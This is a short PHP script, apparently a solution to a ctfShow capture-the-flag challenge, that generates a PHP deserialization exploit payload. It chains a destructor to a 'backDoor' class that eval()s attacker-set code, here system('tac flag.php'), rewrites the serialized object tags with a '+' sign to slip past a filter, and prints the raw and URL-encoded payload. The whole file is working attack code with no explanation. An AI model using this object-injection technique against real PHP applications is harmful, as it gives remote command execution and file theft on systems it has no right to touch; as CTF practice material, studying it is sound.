<?php
class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;
    public $class = 'info';

    public function __construct(){
        $this->class=new info();
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function __destruct(){
        $this->class->getInfo();
    }

}

class info{
    public $user='xxxxxx';
    public function getInfo(){
        return $this->user;
    }
}

class backDoor{
    public $code;
    public function getInfo(){
        eval($this->code);
    }
}

$b = new backDoor();
$b->code = "system('tac flag.php');";
$c = new ctfShowUser();
$c->class = $b;

$cc = serialize($c);
$mdf = preg_replace('/O:(\d+):/i', 'O:+$1:',$cc);

echo $mdf."\n";
echo urlencode($mdf);

?>
